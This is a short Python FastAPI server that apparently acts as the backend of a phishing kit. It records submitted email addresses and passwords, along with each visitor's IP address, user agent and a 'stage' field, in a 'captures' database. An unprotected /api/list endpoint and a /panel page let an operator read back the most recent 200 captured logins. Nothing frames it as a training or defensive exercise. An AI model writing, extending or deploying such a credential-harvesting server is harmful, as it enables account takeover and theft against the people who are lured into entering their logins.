import os, sqlite3, json
from datetime import datetime
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse

app = FastAPI()
DB = "captures.db"

def db():
    c = sqlite3.connect(DB)
    c.execute("""CREATE TABLE IF NOT EXISTS captures (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        ts TEXT, ip TEXT, ua TEXT, stage TEXT,
        email TEXT, password TEXT, cookies TEXT)""")
    return c

@app.get("/", response_class=HTMLResponse)
async def index():
    return open("index.html").read()

@app.post("/api/capture")
async def capture(req: Request):
    data = await req.json()
    c = db()
    c.execute("INSERT INTO captures (ts, ip, ua, stage, email, password, cookies) VALUES (?,?,?,?,?,?,?)",
              (datetime.utcnow().isoformat(), req.client.host, req.headers.get("user-agent", ""),
               data.get("stage"), data.get("email"), data.get("password"), ""))
    c.commit(); c.close()
    return {"ok": True}

@app.get("/api/list")
async def list_captures():
    c = db()
    rows = c.execute("SELECT id, ts, ip, stage, email, password, cookies FROM captures ORDER BY id DESC LIMIT 200").fetchall()
    c.close()
    return [{"id": r[0], "ts": r[1], "ip": r[2], "stage": r[3], "email": r[4], "password": r[5], "cookies": r[6]} for r in rows]

@app.get("/panel", response_class=HTMLResponse)
async def panel():
    return open("panel.html").read()

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=int(os.environ.get("PORT", 8000)))
